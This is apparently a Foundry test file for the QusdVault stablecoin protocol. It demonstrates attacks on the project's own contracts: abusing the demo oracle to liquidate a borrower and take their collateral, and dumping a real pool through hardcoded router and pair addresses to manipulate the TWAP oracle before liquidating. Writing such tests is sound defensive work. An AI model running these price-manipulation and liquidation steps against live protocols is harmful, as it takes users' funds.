// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {QusdVault} from "../src/QusdVault.sol";
import {DemoOracle} from "../src/DemoOracle.sol";
import {QwapTwapOracle, IQwapPair} from "../src/QwapTwapOracle.sol";
import {MockOracle} from "./QusdVault.t.sol";

interface IRouter {
    function swapExactETHForTokens(uint256, address[] calldata, address, uint256) external payable returns (uint256[] memory);
}

/// fixed*: the attack no longer pays. attack*: known risk that still works, see the docs page.
contract HackTest is Test {
    address victim = makeAddr("victim");
    address eve = makeAddr("eve");
    address treasury = makeAddr("treasury");

    function _vault(address oracle) internal returns (QusdVault v) {
        v = new QusdVault("q", "q", QwapTwapOracle(oracle), 1e18, 50_000e18, treasury);
        vm.deal(victim, 1_000_000e18);
        vm.deal(eve, 1_000_000e18);
    }

    function test_fixed1_demoMarketCannotBeBricked() public {
        DemoOracle o = new DemoOracle();
        QusdVault v = new QusdVault("q", "q", o, 1e18, type(uint256).max, treasury);
        vm.deal(victim, 1000e18);
        vm.deal(eve, 1_000_000e18);
        vm.startPrank(eve);
        o.setPrice(1000e18);
        v.depositAndMint{value: 1_000_000e18}(600_000_000e18);
        o.setPrice(0.5e18);
        vm.stopPrank();
        vm.prank(victim);
        v.depositAndMint{value: 100e18}(1e18);
    }

    function test_fixed2_redeemingAtTheEdgeOfTheBandLosesMoney() public {
        MockOracle o = new MockOracle();
        QusdVault v = _vault(address(o));
        vm.prank(victim);
        v.depositAndMint{value: 4000e18}(1000e18);
        vm.prank(eve);
        v.depositAndMint{value: 8000e18}(1000e18);
        uint256 before = eve.balance;
        vm.prank(eve);
        v.redeem(victim, 1000e18);
        // the market is the full allowed 2% above the average
        assertLt((eve.balance - before) * 0.51e18 / 1e18, 1000e18);
    }

    function test_attack5_anyoneCanTakeRealQmsFromADemoBorrower() public {
        DemoOracle o = new DemoOracle();
        QusdVault v = new QusdVault("q", "q", o, 1e18, type(uint256).max, treasury);
        vm.deal(victim, 100e18);
        vm.deal(eve, 1e18);
        vm.prank(victim);
        v.depositAndMint{value: 100e18}(25e18);
        vm.startPrank(eve);
        o.setPrice(1000e18);
        v.depositAndMint{value: 1e18}(25e18); // free qUSD to liquidate with
        o.setPrice(0.3e18);
        v.liquidate(victim);
        vm.stopPrank();
        assertGt(eve.balance, 90e18); // put in 1 QMS, walked away with the victim's
    }

    function test_attack3_dumpPoolThenLiquidate() public {
        if (block.chainid != 19480) vm.skip(true);
        address pair = 0x4B27678442acd1C273dbA99E250eFdc6FEEBdB10;
        QwapTwapOracle o = new QwapTwapOracle(IQwapPair(pair), 30 minutes, 2 hours, 1000, 10_000e6);
        QusdVault v = _vault(address(o));
        vm.warp(block.timestamp + 30 minutes);
        (uint256 p,) = o.read();
        vm.prank(victim);
        v.depositAndMint{value: 2000e18 * 1e18 / p}(1000e18); // 200%
        vm.prank(eve);
        v.depositAndMint{value: 6000e18 * 1e18 / p}(1000e18);

        address[] memory path = new address[](2);
        path[0] = 0x9AA510295aC664A3d5A3182a3eFe959DE2B12c34;
        path[1] = 0xDd4D61DF875cc613E1372c78827a5F4C2741bf11;
        (uint112 r0,,) = IQwapPair(pair).getReserves();
        uint256 dump = uint256(r0) / 2;
        vm.deal(eve, dump);
        vm.prank(eve);
        IRouter(0x59Ca63b6C1e0B42377edB27d93AA9c1a211f1cb1).swapExactETHForTokens{value: dump}(0, path, eve, block.timestamp);

        o.update();
        vm.warp(block.timestamp + 30 minutes); // nobody arbitrages the pool back
        (, bool healthy) = o.read();
        vm.prank(eve);
        if (!healthy) vm.expectRevert(QusdVault.OracleUnhealthy.selector); // the dump is caught by the spot gap check
        v.liquidate(victim);
        (, uint256 debt) = v.vaults(victim);
        assertEq(debt == 0, healthy);
        emit log_named_uint("QMS sold to move the price", dump / 1e18);
        emit log_named_string("oracle healthy during liquidation", healthy ? "yes" : "no");
    }

    function test_attack4_dustAndUnderwaterVaultsAreNeverWorthClearing() public {
        MockOracle o = new MockOracle();
        QusdVault v = _vault(address(o));
        vm.prank(victim);
        v.depositAndMint{value: 2000e18}(500e18);
        o.set(0.2e18, true); // collateral 400 USD, debt 500
        uint256 before = victim.balance;
        vm.prank(victim);
        v.liquidate(victim); // the only holder of the qUSD
        assertEq((victim.balance - before) * 0.2e18 / 1e18, 400e18); // pays 500 to get 400: nobody will
    }
}
